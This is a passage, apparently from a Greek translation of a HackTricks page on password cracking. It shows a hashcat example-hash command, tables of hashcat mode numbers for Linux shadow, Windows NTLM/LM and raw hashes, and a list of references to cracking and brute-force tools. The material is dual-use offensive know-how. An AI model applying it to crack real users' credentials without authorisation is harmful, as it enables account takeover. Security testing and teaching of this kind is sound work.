Συγκρίνετε την απόδοση υποψήφιων κωδικών με εκείνη των φθηνότερων εκτελέσεων κανόνων, μασκών και μοντέλων εκπαιδευμένων στον στόχο, προτού διαθέσετε μεγαλύτερο προϋπολογισμό. Το μοντέλο δημιουργεί εικασίες· το Hashcat εξακολουθεί να τις δοκιμάζει απέναντι στα hashes.<sup>[[13]](#references)[[14]](#references)</sup>

#### <span class="translation-source-anchor" id="hashcat-modes"></span>Λειτουργίες του Hashcat

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Σπάσιμο κατακερματισμών Linux - αρχείο /etc/shadow

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Σπάσιμο κατακερματισμών Windows

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Σπάσιμο κατακερματισμών συνηθισμένων εφαρμογών

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Μέσα στο GoBruteforcer: προεπιλεγμένες ρυθμίσεις διακομιστών που δημιουργούνται από AI, αδύναμοι κωδικοί πρόσβασης και εκστρατείες με επίκεντρο τα κρυπτονομίσματα](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [Πηγαίος κώδικας για τον μετατροπέα `office2john.py` του John the Ripper](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Παραδείγματα κατακερματισμών Hashcat και λειτουργίες Microsoft Office](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Επίθεση συνδυασμού του Hashcat](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Σχεδιασμός διαχείρισης διαπιστευτηρίων](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [Αποθετήριο HashcatRosetta](https://github.com/bandrel/HashcatRosetta)
- [7] [Υλοποίηση αρχείου αποσφαλμάτωσης του Hashcat](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Βοήθεια γραμμής εντολών του Hashcat](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: Διαβάζοντας τη Rosetta Stone του σπασίματος κωδικών πρόσβασης](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [Αποθετήριο και χρήση του PCFG Cracker](https://github.com/lakiw/pcfg_cracker)
- [11] [Αποθετήριο και οδηγός χρήσης του OMEN](https://github.com/RUB-SysSec/OMEN)
- [12] [Αρχικό ζήτημα του Spoonman και σχεδιασμός παραγωγής κανόνων](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [Αποθετήριο hate_crack και τεκμηρίωση επιθέσεων](https://github.com/trustedsec/hate_crack)
- [14] [Τι νέο υπάρχει στο hate_crack από την έκδοση 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [Πολιτική προορισμού LLM του hate_crack](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [Χρήση του bkcrack](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [Οδηγός bkcrack με γνωστό απλό κείμενο](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
- [18] [Αποθετήριο και χρήση του BruteSpray](https://github.com/x90skysn3k/brutespray)
- [19] [Αποθετήριο και χρήση του bruter](https://github.com/vflame6/bruter)
- [20] [Οδηγός χρήσης του Cobalt Strike: Εκκίνηση του Team Server](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/welcome_starting-cs-team-server.htm)
- [21] [Ρυθμίσεις παραμέτρων του Neo4j: `dbms.security.auth_max_failed_attempts` και `dbms.security.auth_lock_time`](https://neo4j.com/docs/operations-manual/current/configuration/configuration-settings/#config_dbms.security.auth_max_failed_attempts)
- [22] [Κλείδωμα χρήστη στο Vault](https://developer.hashicorp.com/vault/docs/concepts/user-lockout)
{{#include ../banners/hacktricks-training.md}}
